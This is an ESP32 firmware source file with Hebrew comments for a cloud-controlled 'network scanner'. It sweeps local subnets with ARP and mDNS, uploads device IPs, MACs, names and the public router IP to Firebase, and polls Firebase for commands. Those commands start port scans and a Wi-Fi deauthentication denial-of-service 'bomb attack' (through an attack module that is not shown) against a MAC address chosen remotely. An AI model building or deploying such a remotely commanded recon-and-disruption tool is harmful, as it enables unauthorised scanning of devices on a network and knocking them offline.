#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_system.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "cJSON.h"
#include "lwip/etharp.h"
#include "lwip/ip4_addr.h"
#include "lwip/inet.h"
#include "lwip/sockets.h"
#include "tcpip_adapter.h"
#include "driver/gpio.h"
#include "driver/i2c.h"

// ייבוא ספריית mDNS
#include "mdns.h"

#include "wifi_connect.h"
#include "firebase_client.h"
#include "public_ip.h"
#include "u8g2.h"
#include "u8g2_esp32_hal.h"
#include "attack.h" 

static const char *TAG = "Network_Scanner";

#define I2C_MASTER_SCL_IO 22
#define I2C_MASTER_SDA_IO 21
#define I2C_MASTER_NUM    I2C_NUM_0
#define I2C_MASTER_FREQ_HZ 400000

// --- הגדרות זיכרון MAC למניעת כפילויות ---
#define MAX_KNOWN_DEVICES 300
typedef struct {
    uint8_t mac[6];
} known_device_t;
known_device_t known_devices[MAX_KNOWN_DEVICES];
int known_device_count = 0;

// --- הגדרות זיכרון mDNS ---
#define MAX_MDNS_CACHE 50
typedef struct {
    char ip[16];
    char hostname[64];
} mdns_cache_t;
mdns_cache_t mdns_cache[MAX_MDNS_CACHE];
int mdns_cache_count = 0;

u8g2_t u8g2;

char last_command_ip[20] = "NONE";
char last_attack_mac[20] = "NONE";

void i2c_master_init(void) {
    i2c_config_t conf = {
        .mode = I2C_MODE_MASTER,
        .sda_io_num = I2C_MASTER_SDA_IO,
        .scl_io_num = I2C_MASTER_SCL_IO,
        .sda_pullup_en = GPIO_PULLUP_ENABLE,
        .scl_pullup_en = GPIO_PULLUP_ENABLE,
        .master.clk_speed = I2C_MASTER_FREQ_HZ,
    };
    i2c_param_config(I2C_MASTER_NUM, &conf);
    i2c_driver_install(I2C_MASTER_NUM, conf.mode, 0, 0, 0);
}

void update_display(const char *line1, const char *line2) {
    u8g2_ClearBuffer(&u8g2);
    u8g2_SetFont(&u8g2, u8g2_font_6x10_tf);
    u8g2_DrawStr(&u8g2, 2, 15, line1);
    if(line2) u8g2_DrawStr(&u8g2, 2, 35, line2);
    u8g2_SendBuffer(&u8g2);
}

void parse_mac_string(const char *str, uint8_t *mac) {
    unsigned int temp[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", 
               &temp[0], &temp[1], &temp[2], &temp[3], &temp[4], &temp[5]) == 6) {
        for (int i = 0; i < 6; i++) mac[i] = (uint8_t)temp[i];
    }
}

bool is_device_new(uint8_t *mac) {
    for (int i = 0; i < known_device_count; i++) {
        if (memcmp(known_devices[i].mac, mac, 6) == 0) return false;
    }
    if (known_device_count < MAX_KNOWN_DEVICES) {
        memcpy(known_devices[known_device_count].mac, mac, 6);
        known_device_count++;
        return true; 
    }
    return true; 
}

// --- פונקציות mDNS ---
const char* get_mdns_hostname(const char* ip) {
    for (int i = 0; i < mdns_cache_count; i++) {
        if (strcmp(mdns_cache[i].ip, ip) == 0) {
            return mdns_cache[i].hostname;
        }
    }
    return ""; // מחזיר ריק אם לא מצאנו שם
}

void scan_mdns_services() {
    ESP_LOGI(TAG, "Starting mDNS Discovery...");
    update_display("mDNS Discovery", "Searching names...");

    // הרחבנו את הרשימה כדי "לדוג" גם מחשבי ווינדוס, טלוויזיות, ורמקולים
    const char * services[] = {"_workstation", "_apple-mobdev2", "_http", "_googlecast", "_smb", "_spotify-connect", "_airplay"};
    int num_services = sizeof(services) / sizeof(services[0]);

    for (int i = 0; i < num_services; i++) {
        mdns_result_t * results = NULL;
        // חיפוש למשך 2 שניות לכל סוג שירות
        esp_err_t err = mdns_query_ptr(services[i], "_tcp", 2000, 20, &results);
        
        if (!err && results) {
            mdns_result_t * r = results;
            while (r) {
                if (r->addr && r->addr->addr.type == ESP_IPADDR_TYPE_V4) {
                    char *ip_str = ip4addr_ntoa((const ip4_addr_t*)&r->addr->addr.u_addr.ip4);
                    
                    bool found = false;
                    for (int c = 0; c < mdns_cache_count; c++) {
                        if (strcmp(mdns_cache[c].ip, ip_str) == 0) {
                            found = true; break;
                        }
                    }

                    if (!found && mdns_cache_count < MAX_MDNS_CACHE) {
                        strcpy(mdns_cache[mdns_cache_count].ip, ip_str);
                        
                        // --- התיקון הקריטי: לוקחים קודם את השם הידידותי למשתמש! ---
                        char* best_name = "Unknown";
                        if (r->instance_name && strlen(r->instance_name) > 0) {
                            best_name = r->instance_name;
                        } else if (r->hostname && strlen(r->hostname) > 0) {
                            best_name = r->hostname;
                        }

                        strncpy(mdns_cache[mdns_cache_count].hostname, best_name, 63);
                        mdns_cache_count++;
                        ESP_LOGI(TAG, "💡 mDNS Friendly Name Found: %s -> %s", ip_str, best_name);
                    }
                }
                r = r->next;
            }
            mdns_query_results_free(results);
        }
    }
}

// --- פונקציות התקפה וסריקה מוגנת ---
void perform_deauth_attack(const char *target_mac_str) {
    ESP_LOGW(TAG, "!!! PREPARING BOMB ATTACK ON: %s !!!", target_mac_str);
    update_display("ATTACKING:", target_mac_str);

    wifi_ap_record_t ap_info;
    if (esp_wifi_sta_get_ap_info(&ap_info) != ESP_OK) return;

    attack_target_t target;
    parse_mac_string(target_mac_str, target.target_mac);
    memcpy(target.ap_mac, ap_info.bssid, 6);
    target.channel = ap_info.primary;

    attack_dos_start(&target, 60);

    ESP_LOGI(TAG, "Waiting for network stability...");
    tcpip_adapter_ip_info_t ip_info;
    int retry_ip = 0;
    while (retry_ip < 20) {
        if (tcpip_adapter_get_ip_info(TCPIP_ADAPTER_IF_STA, &ip_info) == ESP_OK && ip_info.ip.addr != 0) break;
        vTaskDelay(pdMS_TO_TICKS(1000));
        retry_ip++;
    }
    vTaskDelay(pdMS_TO_TICKS(2000));
    firebase_set_data("commands/attack_target", "NONE"); 
    update_display("Attack Finished", "Scan Resuming...");
}

void perform_targeted_port_scan(const char *target_ip) {
    ESP_LOGI(TAG, "Scanning Ports on %s", target_ip);
    update_display("Port Scanning:", target_ip);
    
    TickType_t start_time = xTaskGetTickCount();
    const TickType_t max_scan_time = pdMS_TO_TICKS(60000);
    firebase_set_data("scan_results/last_scan", "{\"status\":\"Scanning...\"}");

    int ports[] = {21, 22, 80, 443, 445, 3389, 8080};
    int num_ports = sizeof(ports) / sizeof(ports[0]);
    
    cJSON *res = cJSON_CreateObject();
    cJSON_AddStringToObject(res, "ip", target_ip);
    cJSON_AddStringToObject(res, "status", "Completed");

    for (int i = 0; i < num_ports; i++) {
        if ((xTaskGetTickCount() - start_time) > max_scan_time) break;

        struct sockaddr_in dest_addr;
        dest_addr.sin_family = AF_INET;
        dest_addr.sin_port = htons(ports[i]);
        dest_addr.sin_addr.s_addr = inet_addr(target_ip);

        int sock = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
        if (sock < 0) continue;
        
        struct timeval tv;
        tv.tv_sec = 2; tv.tv_usec = 0;
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

        char key[10]; sprintf(key, "p%d", ports[i]);
        if (connect(sock, (struct sockaddr *)&dest_addr, sizeof(dest_addr)) == 0) cJSON_AddStringToObject(res, key, "OPEN");
        else cJSON_AddStringToObject(res, key, "CLOSED");
        close(sock);
        vTaskDelay(pdMS_TO_TICKS(50));
    }
    
    char *json = cJSON_PrintUnformatted(res);
    firebase_set_data("scan_results/last_scan", json);
    free(json); cJSON_Delete(res);
    firebase_set_data("commands/scan_target", "NONE");
}

void check_for_remote_commands() {
    tcpip_adapter_ip_info_t ip_info;
    if (tcpip_adapter_get_ip_info(TCPIP_ADAPTER_IF_STA, &ip_info) != ESP_OK || ip_info.ip.addr == 0) return; 

    char *cmd_ip = firebase_get_data("commands/scan_target");
    if (cmd_ip) {
        if (strcmp(cmd_ip, "NONE") != 0 && strlen(cmd_ip) > 6) {
            if (strcmp(cmd_ip, last_command_ip) != 0) {
                strncpy(last_command_ip, cmd_ip, 19);
                perform_targeted_port_scan(cmd_ip);
            }
        }
        free(cmd_ip);
    }

    char *cmd_mac = firebase_get_data("commands/attack_target");
    if (cmd_mac) {
        if (strcmp(cmd_mac, "NONE") != 0 && strlen(cmd_mac) > 10) {
             if (strcmp(cmd_mac, last_attack_mac) != 0) {
                strncpy(last_attack_mac, cmd_mac, 19);
                perform_deauth_attack(cmd_mac);
             }
        }
        free(cmd_mac);
    }
}

// --- WIDE ARP Scan ---
void send_arp_full_scan(int oct1, int oct2, int oct3_base) {
    void * netif = NULL; tcpip_adapter_get_netif(0, &netif);
    struct netif *netif_interface = (struct netif *)netif;
    
    int start_oct3 = oct3_base - 2;
    int end_oct3 = oct3_base + 2;
    if (start_oct3 < 0) start_oct3 = 0;
    if (end_oct3 > 255) end_oct3 = 255;

    ESP_LOGW(TAG, "Starting WIDE Scan from %d.%d.%d.x to %d.%d.%d.x", oct1, oct2, start_oct3, oct1, oct2, end_oct3);

    for (int oct3 = start_oct3; oct3 <= end_oct3; oct3++) {
        ESP_LOGI(TAG, ">>> Scanning Subnet: %d.%d.%d.1-255 <<<", oct1, oct2, oct3);

        for (int i = 1; i < 255; i++) {
            if (i % 50 == 0) { 
                check_for_remote_commands(); 
                char buf[64]; 
                snprintf(buf, sizeof(buf), "Scan: .%d.%d", oct3, i);
                update_display("Scanning Wide...", buf);
            }

            char test_ip_str[32]; 
            snprintf(test_ip_str, sizeof(test_ip_str), "%d.%d.%d.%d", oct1, oct2, oct3, i);
            ip_addr_t test_ip; ipaddr_aton(test_ip_str, &test_ip);
            etharp_request(netif_interface, (ip4_addr_t*)&test_ip);
            vTaskDelay(pdMS_TO_TICKS(5));
        }
    }
    
    vTaskDelay(pdMS_TO_TICKS(1000)); 

    for (int oct3 = start_oct3; oct3 <= end_oct3; oct3++) {
        for (int i = 1; i < 255; i++) {
            char test_ip_str[32]; 
            snprintf(test_ip_str, sizeof(test_ip_str), "%d.%d.%d.%d", oct1, oct2, oct3, i);
            ip_addr_t test_ip; ipaddr_aton(test_ip_str, &test_ip);
            
            ip4_addr_t *ipaddr_ret = NULL; 
            struct eth_addr *eth_ret = NULL;
            
            if (etharp_find_addr(NULL, (ip4_addr_t*)&test_ip, &eth_ret, (const ip4_addr_t**)&ipaddr_ret) >= 0) {
                if (!is_device_new(eth_ret->addr)) continue; 

                char mac[20];
                sprintf(mac, "%02X:%02X:%02X:%02X:%02X:%02X",
                        eth_ret->addr[0], eth_ret->addr[1], eth_ret->addr[2],
                        eth_ret->addr[3], eth_ret->addr[4], eth_ret->addr[5]);
                
                // --- השילוב: שליפה מהמטמון של mDNS ---
                const char *mdns_name = get_mdns_hostname(test_ip_str);
                
                // שליחה לפיירבייס עם השם (או עם "" אם לא מצאנו שם)
                firebase_send_device(ipaddr_ntoa(&test_ip), mac, mdns_name);
                
                if (strlen(mdns_name) > 0) {
                    ESP_LOGI(TAG, "✅ NEW Device: IP=%s MAC=%s NAME=%s", test_ip_str, mac, mdns_name);
                } else {
                    ESP_LOGI(TAG, "NEW Device Found: IP=%s MAC=%s", test_ip_str, mac);
                }
                
                update_display("New Device:", test_ip_str);
                vTaskDelay(pdMS_TO_TICKS(20));
            }
        }
    }
}

static void scanner_task(void *pvParameters) {
    tcpip_adapter_ip_info_t ip_info;
    vTaskDelay(pdMS_TO_TICKS(4000));

    // הדלקת שירות mDNS ב-ESP32
    ESP_ERROR_CHECK(mdns_init());
    mdns_hostname_set("esp32-scanner");
    mdns_instance_name_set("ESP32 Network Scanner");

    int ip_octets[4] = {192, 168, 1, 0}; 
    if (tcpip_adapter_get_ip_info(0, &ip_info) == ESP_OK) {
        char *ip_str = ip4addr_ntoa(&ip_info.ip);
        sscanf(ip_str, "%d.%d.%d.%d", &ip_octets[0], &ip_octets[1], &ip_octets[2], &ip_octets[3]);
    }

    int count = 0;
    while (1) {
        check_for_remote_commands();
        
        if (count++ > 3) { 
             char *pub = (char*)fetch_public_ip();
             if(pub) {
                 firebase_set_router_ip(pub);
                 update_display("Router IP:", pub);
                 vTaskDelay(pdMS_TO_TICKS(2000));
             }
             count = 0;
        }

        // 1. קודם כל עושים סריקת mDNS כדי לאסוף שמות באוויר
        scan_mdns_services();
        
        // 2. מבצעים סריקת ARP כדי למצוא MACs, והיא תשתמש בשמות שאספנו!
        send_arp_full_scan(ip_octets[0], ip_octets[1], ip_octets[2]);
        
        vTaskDelay(pdMS_TO_TICKS(4000));
    }
}

void app_main() {
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);
    
    i2c_master_init();
    u8g2_esp32_hal_t u8g2_hal = { .sda_pin = I2C_MASTER_SDA_IO, .scl_pin = I2C_MASTER_SCL_IO };
    u8g2_esp32_hal_init(u8g2_hal);
    u8g2_Setup_sh1106_i2c_128x64_noname_f(&u8g2, U8G2_R0, u8g2_esp32_i2c_byte_cb, u8g2_esp32_gpio_and_delay_cb);
    u8g2_InitDisplay(&u8g2);
    u8g2_SetPowerSave(&u8g2, 0);

    wifi_init_sta();
    
    // הגדלנו את הזיכרון ל-32768 בדיוק כמו שהצעת, כדי למנוע קריסות מ-mDNS!
    xTaskCreate(scanner_task, "scan", 32768, NULL, 5, NULL);
}